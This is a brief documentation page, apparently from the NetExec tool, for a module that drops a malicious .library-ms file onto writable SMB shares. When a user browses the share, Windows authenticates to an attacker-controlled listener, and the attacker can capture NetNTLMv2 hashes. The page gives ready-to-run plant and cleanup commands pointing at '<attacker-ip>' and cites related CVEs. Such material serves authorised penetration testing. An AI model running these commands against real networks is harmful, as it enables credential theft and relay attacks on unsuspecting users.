# Drop `.library-ms` for NTLM Coercion

The `drop-library-ms` module drops a malicious `.library-ms` onto writable SMB shares. When a user browses the share, Windows contacts your listener and you can capture NetNTLMv2.

The module cites **CVE-2025-24054** / related Library-MS NTLM research; Neff's announcement also references **CVE-2025-24071**.

***

#### Usage

### Plant the file

```bash
nxc smb <ip> -u user -p 'PASSWORD' -M drop-library-ms -o SERVER=<attacker-ip> NAME=test
```

### Clean up

```bash
nxc smb <ip> -u user -p 'PASSWORD' -M drop-library-ms -o SERVER=<attacker-ip> NAME=test CLEANUP=True
```

### Module options

| Option | Description | Required |
| --- | --- | --- |
| `SERVER` | Attacker / Responder / relay listener IP or hostname | Yes (required by the module even when `CLEANUP=True`) |
| `NAME` | Base name of the `.library-ms` file (without extension) | Yes |
| `IGNORE` | Comma-separated shares to skip | No (default: `C$,ADMIN$,NETLOGON,SYSVOL`) |
| `CLEANUP` | Delete previously dropped files (`True`/`False`) | No |

#### References
